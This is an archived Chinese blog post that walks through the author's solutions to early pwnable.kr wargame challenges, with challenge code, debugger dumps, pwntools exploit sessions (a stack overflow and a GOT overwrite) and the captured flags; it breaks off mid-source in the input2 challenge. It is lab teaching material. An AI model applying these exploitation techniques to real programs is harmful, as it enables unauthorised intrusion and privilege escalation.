---
title: Pwnable.kr 刷题记录
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/b7a8ad
published_at: '2026-05-03'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Pwn
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:c12f1c1d4561a0d5e7986f1e735c17043b505baf2027d92c671d9713b949a426
---

> **原文标题**：Pwnable.kr 刷题记录
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/b7a8ad>
> **发布日期**：2026-05-03 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

May 3, 2026

/ Update
Jun 15, 2026

362 min

中文

[Pwn](/tags/pwn/)

这个靶场早有耳闻：[https://pwnable.kr/play.php ↗](https://pwnable.kr/play.php)
，循序渐进

## Toddler’s Bottle

### fd

> Mommy! what is a file descriptor in Linux?
>
> - try to play the wargame your self but if you are ABSOLUTE beginner, follow this tutorial link:
>   [https://youtu.be/971eZhMHQQw ↗](https://youtu.be/971eZhMHQQw)
>
> ssh [fd@pwnable.kr](mailto:fd@pwnable.kr)
> -p2222 (pw:guest)

第一题就把内容全写一下吧：

```console
ssh fd@pwnable.kr -p2222
fd@pwnable.kr's password:
██     ██ ███████ ██       ██████  ██████  ███    ███ ███████     ████████  ██████
██     ██ ██      ██      ██      ██    ██ ████  ████ ██             ██    ██    ██
██  █  ██ █████   ██      ██      ██    ██ ██ ████ ██ █████          ██    ██    ██
██ ███ ██ ██      ██      ██      ██    ██ ██  ██  ██ ██             ██    ██    ██
 ███ ███  ███████ ███████  ██████  ██████  ██      ██ ███████        ██     ██████

██████  ██     ██ ███    ██  █████  ██████  ██      ███████    ██   ██ ██████
██   ██ ██     ██ ████   ██ ██   ██ ██   ██ ██      ██         ██  ██  ██   ██
██████  ██  █  ██ ██ ██  ██ ███████ ██████  ██      █████      █████   ██████
██      ██ ███ ██ ██  ██ ██ ██   ██ ██   ██ ██      ██         ██  ██  ██   ██
██       ███ ███  ██   ████ ██   ██ ██████  ███████ ███████ ██ ██   ██ ██   ██

Admin: daehee (daehee87@khu.ac.kr)
Please note that server is under renewal/update.
Please don't brute-force the resource, be kind to other users.
Installed Tools: pwndbg, qemu, python2, python3
(let admin know if some essential tool is missing)
**IMPORTANT: stuff under /tmp can be erased. "/usr/local/bin/cleanup_tmp.sh" runs every 24H **
fd@ubuntu:~$ ls
fd  fd.c  flag
fd@ubuntu:~$ cat flag
cat: flag: Permission denied
fd@ubuntu:~$ cat fd.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
char buf[32];
int main(int argc, char* argv[], char* envp[]){
        if(argc<2){
                printf("pass argv[1] a number\n");
                return 0;
        }
        int fd = atoi( argv[1] ) - 0x1234;
        int len = 0;
        len = read(fd, buf, 32);
        if(!strcmp("LETMEWIN\n", buf)){
                printf("good job :)\n");
                setregid(getegid(), getegid());
                system("/bin/cat flag");
                exit(0);
        }
        printf("learn about Linux file IO\n");
        return 0;

}
```

主要是利用给的fd，要求看懂C语言代码：

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
char buf[32];
int main(int argc, char* argv[], char* envp[]){
        // 检查命令行参数：必须传入至少一个参数 argv[1]
        if(argc<2){
                printf("pass argv[1] a number\n");
                return 0;
        }

        // 将传入的字符串转为整数，并减去 0x1234（十进制 4660）
        int fd = atoi( argv[1] ) - 0x1234;
        int len = 0;

        // 从文件描述符 fd 读取最多 32 字节到 buf 中
        // 若 fd=0，此处等价于等待用户输入（或接收管道数据）
        len = read(fd, buf, 32);

        // 严格比较 buf 内容是否为 "LETMEWIN\n"（注意必须包含换行符）
        if(!strcmp("LETMEWIN\n", buf)){
                printf("good job :)\n");

                // 该二进制文件通常被设置了 setgid 位（chmod g+s），且属于能读取 flag 的特殊用户组。
                // setregid() 将真实组ID(RGID)和有效组ID(EGID)都设为当前 EGID
                setregid(getegid(), getegid());
                system("/bin/cat flag");
                exit(0);
        }
        printf("learn about Linux file IO\n");
        return 0;
}
```

```console
fd@ubuntu:~$ ./fd 4660
LETMEWIN
good job :)
Mama! Now_I_understand_what_file_descriptors_are!
fd@ubuntu:~$
```

flag:`Mama! Now_I_understand_what_file_descriptors_are!`

### collision

> Daddy told me about cool MD5 hash collision today.
> I wanna do something like that too!
>
> ssh [col@pwnable.kr](mailto:col@pwnable.kr)
> -p2222 (pw:guest)

```c
#include <stdio.h>
#include <string.h>
unsigned long hashcode = 0x21DD09EC;
unsigned long check_password(const char* p){
    // 强制转换为整型指针，地址和值都没变化，只是告诉系统，按整数方式读取。
        int* ip = (int*)p;
        int i;
        int res=0;
    //int是4字节存储的，所以每次循环读取4字节，累加
        for(i=0; i<5; i++){
            // ip[i]   等价于   *(ip + i)之前的学习讲过的ip就是数组地址
                res += ip[i];
        }
        return res;
}

int main(int argc, char* argv[]){
    //至少有一个参数
        if(argc<2){
                printf("usage : %s [passcode]\n", argv[0]);
                return 0;
        }
    //若参数长度不是20
        if(strlen(argv[1]) != 20){
                printf("passcode length should be 20 bytes\n");
                return 0;
        }
	// 把参数传入上面的函数里，值与hashcode相等就读取flag
        if(hashcode == check_password( argv[1] )){
                setregid(getegid(), getegid());
                system("/bin/cat flag");
                return 0;
        }
        else
                printf("wrong passcode.\n");
        return 0;
}
```

感觉都是在考察C语言，我都忘了好几年了。

我们要传入一个值，20字节长，每4字节是一个整数，5个字节加起来等于`0x21DD09EC`

先随便输入4个，然后另一个多退少补。比如前4个都是0x01010101

```
>>> 0x21DD09EC - 0x01010101 *4
500762088
>>> hex(500762088)
'0x1dd905e8'
```

最后一个是`0x1dd905e8`

由于是小端序，低位要放在低地址，所以这5片都要倒过来，顺序无所谓。由于有不可打印字符，所以用Python传参：

```bash
./col $(python3 -c "import sys; sys.stdout.buffer.write(b'\xe8\x05\xd9\x1d' + b'\x01'*16)")
```

或者这样，顺序无所谓，反正都会加在一起。

```bash
./col $(python3 -c "import sys; sys.stdout.buffer.write(b'\x01\x01\x01\x01'+b'\xe8\x05\xd9\x1d' + b'\x01'*12)")
```

flag：`Two_hash_collision_Nicely`

### bof

> Nana told me that buffer overflow is one of the most common software vulnerability.
> Is that true?
>
> ssh [bof@pwnable.kr](mailto:bof@pwnable.kr)
> -p2222 (pw: guest)

```c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
void func(int key){
        char overflowme[32];
        printf("overflow me : ");
        gets(overflowme);       // smash me!
        if(key == 0xcafebabe){
                setregid(getegid(), getegid());
                system("/bin/sh");
        }
        else{
                printf("Nah..\n");
        }
}
int main(int argc, char* argv[]){
        func(0xdeadbeef);
        return 0;
}
```

```console
bof@ubuntu:~$ checksec bof
[!] Could not populate PLT: Cannot allocate 1GB memory to run Unicorn Engine
[*] '/home/bof/bof'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

这题是栈溢出，但不是自己rop到system，而是把栈里面的0xdeadbeef覆写成0xcafebabe

有个readme：

```console
bof@ubuntu:~$ ls
bof  bof.c  readme
bof@ubuntu:~$ cat readme
bof binary is running at "nc 0 9000" under bof_pwn privilege. get shell and read flag
```

程序开在本地9000端口

调试如下：

```console
pwndbg> stack 24
00:0000│ esp 0xffffd4e0 —▸ 0xffffd4fc ◂— 'AAAA'
01:0004│-044 0xffffd4e4 ◂— 0xffffffff
02:0008│-040 0xffffd4e8 —▸ 0x56555034 ◂— 6
03:000c│-03c 0xffffd4ec —▸ 0x5655620a (func+13) ◂— add ebx, 0x2df6
04:0010│-038 0xffffd4f0 —▸ 0xf7ffd608 (_rtld_global+1512) —▸ 0xf7fc6000 ◂— 0x464c457f
05:0014│-034 0xffffd4f4 ◂— 0x20 /* ' ' */
06:0018│-030 0xffffd4f8 ◂— 0
07:001c│ eax 0xffffd4fc ◂— 'AAAA'
08:0020│-028 0xffffd500 ◂— 0
09:0024│-024 0xffffd504 ◂— 0
0a:0028│-020 0xffffd508 ◂— 0x1000000
0b:002c│-01c 0xffffd50c ◂— 0xb /* '\x0b' */
0c:0030│-018 0xffffd510 —▸ 0xf7fc4540 (__kernel_vsyscall) ◂— push ecx
0d:0034│-014 0xffffd514 ◂— 0
0e:0038│-010 0xffffd518 —▸ 0xf7d954be ◂— '_dl_audit_preinit'
0f:003c│-00c 0xffffd51c ◂— 0xc6a3900
10:0040│-008 0xffffd520 —▸ 0xf7fa7000 (_GLOBAL_OFFSET_TABLE_) ◂— 0x229dac
11:0044│-004 0xffffd524 —▸ 0xffffd614 —▸ 0xffffd75a ◂— '/home/bof/bof'
12:0048│ ebp 0xffffd528 —▸ 0xffffd548 —▸ 0xf7ffd020 (_rtld_global) —▸ 0xf7ffda40 —▸ 0x56555000 ◂— ...
13:004c│+004 0xffffd52c —▸ 0x565562c5 (main+40) ◂— add esp, 0x10
14:0050│+008 0xffffd530 ◂— 0xdeadbeef
15:0054│+00c 0xffffd534 —▸ 0xf7fbe66c —▸ 0xf7ffdba0 —▸ 0xf7fbe780 —▸ 0xf7ffda40 ◂— ...
16:0058│+010 0xffffd538 —▸ 0xf7fbeb30 —▸ 0xf7d97cc6 ◂— 'GLIBC_PRIVATE'
17:005c│+014 0xffffd53c —▸ 0x565562b3 (main+22) ◂— add eax, 0x2d4d
```

距离是52，填入52个垃圾字符，再写入0xcafebabe就行，这题还有一点，我在调试的时候，直接执行是输出一句"overflow me : “，但是远程时，是先让我输入：

```console
bof@ubuntu:~$ nc 0 9000
ls
overflow me : Nah..

bof@ubuntu:~$ ./bof
overflow me : ls
Nah..
```

所以脚本里面要直接发送payload：

```console
bof@ubuntu:~$ python3
Python 3.10.12 (main, Feb  4 2025, 14:57:36) [GCC 11.4.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> from pwn import *
>>> io = remote('0.0.0.0',9000)
[x] Opening connection to 0.0.0.0 on port 9000
[x] Opening connection to 0.0.0.0 on port 9000: Trying 0.0.0.0
[+] Opening connection to 0.0.0.0 on port 9000: Done
>>> payload = b'K'*52 + p32(0xcafebabe)
>>> io.sendline(payload)
>>> io.interactive()
[*] Switching to interactive mode
ls
bof
bof.c
flag
log
super.pl
whoami
bof_pwn
cat flag
Daddy_I_just_pwned_a_buff3r!
```

flag：`Daddy_I_just_pwned_a_buff3r!`

### passcode

> Mommy told me to make a passcode based login system.
> My first trial C implementation compiled without any error!
> Well, there were some compiler warnings, but who cares about that?
>
> ssh [passcode@pwnable.kr](mailto:passcode@pwnable.kr)
> -p2222 (pw:guest)

```console
passcode@ubuntu:~$ tree
.
├── a
│   └── a.out
├── flag
├── passcode
└── passcode.c

1 directory, 4 files
```

```c
#include <stdio.h>
#include <stdlib.h>

void login(){
        int passcode1;
        int passcode2;

        printf("enter passcode1 : ");
        scanf("%d", &passcode1);
        fflush(stdin);
		// 说32比特可以暴破，8位数字
        // ha! mommy told me that 32bit is vulnerable to bruteforcing :)
        printf("enter passcode2 : ");
        scanf("%d", &passcode2);

        printf("checking...\n");
    	// 比对两个密码的预定值
        if(passcode1==123456 && passcode2==13371337){
                printf("Login OK!\n");
                setregid(getegid(), getegid());
                system("/bin/cat flag");
        }
        else{
                printf("Login Failed!\n");
                exit(0);
        }
}

void welcome(){
        char name[100];
        printf("enter you name : ");
        scanf("%100s", name);
        printf("Welcome %s!\n", name);
}

int main(){
        printf("Toddler's Secure Login System 1.1 beta.\n");

        welcome();
        login();

        // something after login...
        printf("Now I can safely trust you that you have credential :)\n");
        return 0;
}
```

两个文件功能一样，但是又有不一样的地方：

```console
passcode@ubuntu:~$ checksec passcode
[*] '/home/passcode/passcode'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
passcode@ubuntu:~$ checksec a/a.out
[!] Could not populate PLT: Cannot allocate 1GB memory to run Unicorn Engine
[*] '/home/passcode/a/a.out'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

a.out可以输入账密的，但是flag不在他的目录，没有cp，mv权限。

a.out报错：

```
[Attaching after Thread 0x7ffff7d83740 (LWP 827536) vfork to child process 827822]
[New inferior 2 (process 827822)]
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
[Detaching vfork parent process 827536 after child exec]
[Inferior 1 (process 827536) detached]
process 827822 is executing new program: /usr/bin/dash
Error in re-setting breakpoint 1: Function "main" not defined.
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
[Attaching after Thread 0x7ffff7d83740 (LWP 827822) vfork to child process 827823]
[New inferior 3 (process 827823)]
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
[Detaching vfork parent process 827822 after child exec]
[Inferior 2 (process 827822) detached]
process 827823 is executing new program: /usr/bin/cat
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
/bin/cat: flag: No such file or directory
[Inferior 3 (process 827823) exited with code 01]
Now I can safely trust you that you have credential :)
```

passcode调试崩掉：

```console
pwndbg>
enter passcode2 : 13371337

Program received signal SIGSEGV, Segmentation fault.
0xf7db0f80 in __vfscanf_internal (s=<optimized out>, format=<optimized out>, argptr=<optimized out>, mode_flags=<optimized out>) at ./stdio-common/vfscanf-internal.c:1896
1896    ./stdio-common/vfscanf-internal.c: No such file or directory.
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
───────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────────────────────────
*EAX  0xcc07c9
*EBX  0x40
*ECX  0xff9ae5e4 ◂— 0x9411af00
*EDX  0x9411af00
*EDI  0xff9ae5e8 —▸ 0xff9ae650 —▸ 0xf7f7d000 (_GLOBAL_OFFSET_TABLE_) ◂— 0x229dac
*ESI  9
*EBP  0xff9ae5b8 —▸ 0xff9ae608 —▸ 0xff9ae618 ◂— 0x1e240
*ESP  0xff9adf90 —▸ 0xf7f7dda0 (_IO_2_1_stdout_) ◂— 0xfbad2a84
*EIP  0xf7db0f80 (__vfscanf_internal+19248) ◂— mov dword ptr [edx], eax
────────────────────────────────────────────────────────────[ DISASM / i386 / set emulate off ]─────────────────────────────────────────────────────────────
 ► 0xf7db0f80 <__vfscanf_internal+19248>    mov    dword ptr [edx], eax     <Cannot dereference [0x9411af00]>
```

a能执行，但是没有不在flag目录里。passcode调试崩掉是因为**把 `EAX` 的值写入 `EDX` 指向的内存**时，edx存的地址是非法的。

这怎么可能，源代码用的是`&passcode2`啊。问了AI，说是二进制文件跟源码不是一套，wcnm

二进制程序login函数用的是`scanf("%d", passcode2);`，

这道题我是没太懂的，有一篇wp极其清楚：[Writeups Kunull.net ↗](https://writeups.kunull.net/Pwnable.kr/Toddler%27s%20Bottle/passcode)

这题没开PIE，name的初始化区域在ebp-0x70，而login里面两个scanf是在ebp-0x10的位置。复用了栈空间。

0x70=112，name是100长度，所以末端距离ebp还有12的距离，而passcode1是0x10=16距离，name的后4字节内容被passcode1当地址写入了。

源代码里还有一个很突兀的`fflush(stdin);`，这里的思路是name最后4字节写这个fflush的地址，passcode1呢就输入system地址，这样就把system写入了fflush，等到执行fflush的时候，就会执行system了。

汇编一下login：获取fflush和system的地址：

```console
pwndbg> disassemble login
```

这里的地址不能信，这是代码段的地址，因为还没有执行，所以got表没更新真实地址。

这里用三种方式都能获取到fflush的got表地址：

```console
pwndbg> got
Filtering out read-only entries (display them with -r or --show-readonly)

State of the GOT of /home/passcode/passcode:
GOT protection: Partial RELRO | Found 10 GOT entries passing the filter
[0x804c00c] __libc_start_main@GLIBC_2.34 -> 0xf7d5f560 (__libc_start_main) ◂— endbr32
[0x804c010] printf@GLIBC_2.0 -> 0xf7d95a90 (printf) ◂— endbr32
[0x804c014] fflush@GLIBC_2.0 -> 0x8049066 (fflush@plt+6) ◂— push 0x10
[0x804c018] __stack_chk_fail@GLIBC_2.4 -> 0x8049076 (__stack_chk_fail@plt+6) ◂— push 0x18
[0x804c01c] getegid@GLIBC_2.0 -> 0x8049086 (getegid@plt+6) ◂— push 0x20 /* 'h ' */
[0x804c020] puts@GLIBC_2.0 -> 0xf7db12a0 (puts) ◂— endbr32
[0x804c024] system@GLIBC_2.0 -> 0x80490a6 (system@plt+6) ◂— push 0x30 /* 'h0' */
[0x804c028] exit@GLIBC_2.0 -> 0x80490b6 (exit@plt+6) ◂— push 0x38 /* 'h8' */
[0x804c02c] setregid@GLIBC_2.0 -> 0x80490c6 (setregid@plt+6) ◂— push 0x40 /* 'h@' */
[0x804c030] __isoc99_scanf@GLIBC_2.7 -> 0xf7d96c60 (__isoc99_scanf) ◂— endbr32
```

还有系统命令：

```console
passcode@ubuntu:~$ objdump -R passcode

passcode:     file format elf32-i386

DYNAMIC RELOCATION RECORDS
OFFSET   TYPE              VALUE
0804bff8 R_386_GLOB_DAT    __gmon_start__@Base
0804bffc R_386_GLOB_DAT    stdin@GLIBC_2.0
0804c00c R_386_JUMP_SLOT   __libc_start_main@GLIBC_2.34
0804c010 R_386_JUMP_SLOT   printf@GLIBC_2.0
0804c014 R_386_JUMP_SLOT   fflush@GLIBC_2.0
0804c018 R_386_JUMP_SLOT   __stack_chk_fail@GLIBC_2.4
0804c01c R_386_JUMP_SLOT   getegid@GLIBC_2.0
0804c020 R_386_JUMP_SLOT   puts@GLIBC_2.0
0804c024 R_386_JUMP_SLOT   system@GLIBC_2.0
0804c028 R_386_JUMP_SLOT   exit@GLIBC_2.0
0804c02c R_386_JUMP_SLOT   setregid@GLIBC_2.0
0804c030 R_386_JUMP_SLOT   __isoc99_scanf@GLIBC_2.7
```

还有readelf：

```console
passcode@ubuntu:~$ readelf -r passcode

Relocation section '.rel.dyn' at offset 0x430 contains 2 entries:
 Offset     Info    Type            Sym.Value  Sym. Name
0804bff8  00000806 R_386_GLOB_DAT    00000000   __gmon_start__
0804bffc  00000a06 R_386_GLOB_DAT    00000000   stdin@GLIBC_2.0

Relocation section '.rel.plt' at offset 0x440 contains 10 entries:
 Offset     Info    Type            Sym.Value  Sym. Name
0804c00c  00000107 R_386_JUMP_SLOT   00000000   __libc_start_main@GLIBC_2.34
0804c010  00000207 R_386_JUMP_SLOT   00000000   printf@GLIBC_2.0
0804c014  00000307 R_386_JUMP_SLOT   00000000   fflush@GLIBC_2.0
0804c018  00000407 R_386_JUMP_SLOT   00000000   __stack_chk_fail@GLIBC_2.4
0804c01c  00000507 R_386_JUMP_SLOT   00000000   getegid@GLIBC_2.0
0804c020  00000607 R_386_JUMP_SLOT   00000000   puts@GLIBC_2.0
0804c024  00000707 R_386_JUMP_SLOT   00000000   system@GLIBC_2.0
0804c028  00000907 R_386_JUMP_SLOT   00000000   exit@GLIBC_2.0
0804c02c  00000b07 R_386_JUMP_SLOT   00000000   setregid@GLIBC_2.0
0804c030  00000c07 R_386_JUMP_SLOT   00000000   __isoc99_scanf@GLIBC_2.7
```

这里一直失败，才知道执行login函数里面的system并不是system的地址，而是从前面各种准备工作开始的。比如setgid之类的代码。
反汇编代码：

```bash
# gdb里面反汇编login函数
disass login

# -d 反汇编，-M intel 使用 intel 语法（更易读），--disassemble 指定反汇编的函数
objdump -d --disassemble=login ./passcode -M intel

# -d 反汇编，-M intel 使用 intel 语法（更易读），-A 显示行数
objdump -d ./passcode -M intel | grep -A 100 "<login>:"
```

不论哪种方法，login段这里很重要，if函数就是cmp（比较）与jne（跳转）的组合。
第1行是与0x1e240（123456）比较，失败就执行下一行 jne，成功就跳过下一行的 jne
第2行同理，成功的话就跳过 jne，可以看到两个jne都是跳到0x80492ce，我们需要跳转到成功代码块，就是第二个jne的下一行，也就是地址0x804928f ，这里会完成各种权限提升，和读取flag操作。

```console
 804927d:       81 7d f0 40 e2 01 00    cmp    DWORD PTR [ebp-0x10],0x1e240
 8049284:       75 48                   jne    80492ce <login+0xd8>
 8049286:       81 7d f4 c9 07 cc 00    cmp    DWORD PTR [ebp-0xc],0xcc07c9
 804928d:       75 3f                   jne    80492ce <login+0xd8>
 804928f:       83 ec 0c                sub    esp,0xc
 8049292:       8d 83 3d e0 ff ff       lea    eax,[ebx-0x1fc3]
 8049298:       50                      push   eax
 8049299:       e8 f2 fd ff ff          call   8049090 <puts@plt>
 804929e:       83 c4 10                add    esp,0x10
 80492a1:       e8 da fd ff ff          call   8049080 <getegid@plt>
 80492a6:       89 c6                   mov    esi,eax
 80492a8:       e8 d3 fd ff ff          call   8049080 <getegid@plt>
 80492ad:       83 ec 08                sub    esp,0x8
 80492b0:       56                      push   esi
 80492b1:       50                      push   eax
 80492b2:       e8 09 fe ff ff          call   80490c0 <setregid@plt>
 80492b7:       83 c4 10                add    esp,0x10
 80492ba:       83 ec 0c                sub    esp,0xc
 80492bd:       8d 83 47 e0 ff ff       lea    eax,[ebx-0x1fb9]
 80492c3:       50                      push   eax
 80492c4:       e8 d7 fd ff ff          call   80490a0 <system@plt>
 80492c9:       83 c4 10                add    esp,0x10
 80492cc:       eb 1c                   jmp    80492ea <login+0xf4>
 80492ce:       83 ec 0c                sub    esp,0xc
```

脚本：

```console
passcode@ubuntu:~$ python
Python 3.10.12 (main, Feb  4 2025, 14:57:36) [GCC 11.4.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> from pwn import *
>>> io = process('./passcode')
[x] Starting local process './passcode'
[+] Starting local process './passcode': pid 1614511
>>> elf = ELF('./passcode')
[*] '/home/passcode/passcode'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
>>> fflush = elf.got['fflush']
>>> sys = 0x804928f
>>> io.recvline()
b"Toddler's Secure Login System 1.1 beta.\n"
>>> payload = b'K'*96  + p32(fflush)
>>> io.sendline(payload)
>>> io.recvline()
b'enter you name : Welcome KKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKK\x14\xc0\x04\x08!\n'
>>> io.sendline(str(sys))
<stdin>:1: BytesWarning: Text is not bytes; assuming ASCII, no guarantees. See https://docs.pwntools.com/#bytes
>>> io.recvall()
[x] Receiving all data
[x] Receiving all data: 0B
[*] Process './passcode' stopped with exit code 0 (pid 1614511)
[x] Receiving all data: 125B
[+] Receiving all data: Done (125B)
b'enter passcode1 : Login OK!\ns0rry_mom_I_just_ign0red_c0mp1ler_w4rning\nNow I can safely trust you that you have credential :)\n'
```

flag：`s0rry_mom_I_just_ign0red_c0mp1ler_w4rning`

tips：IDA里面伪代码是这样的：

```c
int login()
{
  __gid_t v0; // esi
  __gid_t v1; // eax
  int v3; // [esp+8h] [ebp-10h]
  int v4; // [esp+Ch] [ebp-Ch]

  printf("enter passcode1 : ");
  __isoc99_scanf("%d");
  fflush(stdin);
  printf("enter passcode2 : ");
  __isoc99_scanf("%d");
  puts("checking...");
  if ( v3 != 123456 || v4 != 13371337 )
  {
    puts("Login Failed!");
    exit(0);
  }
  puts("Login OK!");
  v0 = getegid();
  v1 = getegid();
  setregid(v1, v0);
  return system("/bin/cat flag");
}
```

可以看到if成功块是第19行的`puts("Login OK!");`。
如果对着`puts("Login OK!");`行按tab，定位汇编，会定位到调用puts函数的汇编，而之前的压参数等操作不好确认。此时`Ctrl A`全选伪代码，右键选择：`Copy to assembly`，就可以把对应伪代码贴到汇编窗口，一一对应，能够精确显示`puts("Login OK!");`代码是从哪一个地址开始的：

```console
.text:0804928F ; 19:   puts("Login OK!");
.text:0804928F                 sub     esp, 0Ch
.text:08049292                 lea     eax, (aLoginOk - 804C000h)[ebx] ; "Login OK!"
.text:08049298                 push    eax             ; s
.text:08049299                 call    _puts
.text:0804929E ; 20:   v0 = getegid();
.text:0804929E                 add     esp, 10h
.text:080492A1                 call    _getegid
.text:080492A6                 mov     esi, eax
.text:080492A8 ; 21:   v1 = getegid();
.text:080492A8                 call    _getegid
.text:080492AD ; 22:   setregid(v1, v0);
.text:080492AD                 sub     esp, 8
.text:080492B0                 push    esi             ; egid
.text:080492B1                 push    eax             ; rgid
.text:080492B2                 call    _setregid
.text:080492B7 ; 23:   return system("/bin/cat flag");
.text:080492B7                 add     esp, 10h
.text:080492BA                 sub     esp, 0Ch
.text:080492BD                 lea     eax, (aBinCatFlag - 804C000h)[ebx] ; "/bin/cat flag"
.text:080492C3                 push    eax             ; command
.text:080492C4                 call    _system
.text:080492C9                 add     esp, 10h
.text:080492CC                 jmp     short loc_80492EA
.text:080492CE ; ---------------------------------------------------------------------------
```

成功地址也是0x0804928F

### random

> Daddy, teach me how to use random value in programming!
>
> ssh [random@pwnable.kr](mailto:random@pwnable.kr)
> -p2222 (pw:guest)

source code :

```c
#include <stdio.h>

int main(){
        unsigned int random;
        random = rand();        // random value!

        unsigned int key=0;
        scanf("%d", &key);

        if( (key ^ random) == 0xcafebabe ){
                printf("Good!\n");
                setregid(getegid(), getegid());
                system("/bin/cat flag");
                return 0;
        }

        printf("Wrong, maybe you should try 2^32 cases.\n");
        return 0;
}
```

```console
random@ubuntu:~$ checksec random
[!] Could not populate PLT: Cannot allocate 1GB memory to run Unicorn Engine
[*] '/home/random/random'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
random@ubuntu:~$ ./random
111
Wrong, maybe you should try 2^32 cases.
```

看样子是猜随机数，gdb调试一下发现不能直接输入`0xcafebabe`的十进制，有个异或在。scp下载到本地

```cmd
scp -P 2222 random@pwnable.kr:/home/random/random C:\Users\Tajang\Desktop\
```

打算用IDA Pro看一下，才想起来有源码。不知道怎么做，随机的跟什么异或啊，又不是php那种`==`有弱比较。
查了一下明白了，rand并非是真随机，是伪随机，是算出来的。给的种子不同，算出来的值也不同。种子需要用srand函数设置。这里没有设置，那rand函数默认用的种子是1，那么生成的随机数序列就是根据1算出来的。这个源码，全世界所有电脑运行出来的随机数序列都是一样的。
例子：

```c
#include <stdio.h>
#include <stdlib.h>

int main(){
    unsigned int random1,random2,random3;

    random1 = rand();
    random2 = rand();
    random3 = rand();
    printf("不设置种子\n");
    printf("%d\n%d\n%d\n\n", random1, random2, random3);

    unsigned int a,b,c;
    srand(1);
    a = rand();
    b = rand();
    c = rand();
    printf("设置种子为1\n");
    printf("%d\n%d\n%d\n\n", a, b, c);

    unsigned int x,y,z;
    srand(2);
    x = rand();
    y = rand();
    z = rand();
    printf("设置种子为2\n");
    printf("%d\n%d\n%d\n", x, y, z);
}
```

output :

```
不设置种子
1804289383
846930886
1681692777

设置种子为1
1804289383
846930886
1681692777

设置种子为2
1505335290
1738766719
190686788
```

可以看到区别，不设置种子与种子1，序列一样的。这里直接计算`0xcafebabe` xor `1804289383`就是key
脚本：

```console
random@ubuntu:~$ python
Python 3.10.12 (main, Feb  4 2025, 14:57:36) [GCC 11.4.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> print(1804289383 ^ 0xcafebabe)
2708864985
>>> quit()
random@ubuntu:~$ ./random
2708864985
Good!
m0mmy_I_can_predict_rand0m_v4lue!
```

### input2

> Mom? how can I pass my input to a computer program?
>
> ssh [input2@pwnable.kr](mailto:input2@pwnable.kr)
> -p2222 (pw:guest)

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <arpa/inet.h>

int main(int argc, char* argv[], char* envp[]){
        printf("Welcome to pwnable.kr\n");
        printf("Let's see if you know how to give input to program\n");
        printf("Just give me correct inputs then you will get the flag :)\n");

        // argv
        // 需100个参数，argv[65]是空字节，argv[66]是空格换行回车
        if(argc != 100) return 0;
        if(strcmp(argv['A'],"\x00")) return 0;
        if(strcmp(argv['B'],"\x20\x0a\x0d")) return 0;
        printf("Stage 1 clear!\n");

        // stdio
        // 像输入写入4字节等于\x00\x0a\x00\xff，向错误写入\x00\x0a\x00\xff
        // memcmp 相等返回0
        char buf[4];
        read(0, buf, 4);
        if(memcmp(buf, "\x00\x0a\x00\xff", 4)) return 0;
        read(2, buf, 4);
        if(memcmp(buf, "\x00\x0a\x02\xff", 4)) return 0;
        printf("Stage 2 clear!\n");

        // env
        // 设置一个环境变量：变量名\xde\xad\xbe\xef (0xdeadbeef)，变量值：\xca\xfe\xba\xbe (0xcafebabe)
        if(strcmp("\xca\xfe\xba\xbe", getenv("\xde\xad\xbe\xef"))) return 0;
        printf("Stage 3 clear!\n");

        // 检查当前目录下一个名为换行符的文件，内容要有4个字节长度，是\x00\x00\x00\x00
        FILE* fp = fopen("\x0a", "r");
        if(!fp) return 0;
        if( fread(buf, 4, 1, fp)!=1 ) return 0;
        if( memcmp(buf, "\x00\x00\x00\x00", 4) ) return 0;
        fclose(fp);
        printf("Stage 4 clear!\n");

        // network
        // C语言网络编程，一堆预设置，总之要往argv[67]代表的端口发送4个字节0xdeadbeef
        int sd, cd;
        struct sockaddr_in saddr, caddr;
        sd = socket(AF_INET, SOCK_STREAM, 0);
        if(sd == -1){
                printf("socket error, tell admin\n");
                return 0;
        }
        saddr.sin_family = AF_INET;
        saddr.sin_addr.s_addr = INADDR_ANY;
        saddr.sin_port = htons( atoi(argv['C']) );
        if(bind(sd, (struct sockaddr*)&saddr, sizeof(saddr)) < 0){
                printf("bind error, use another port\n");
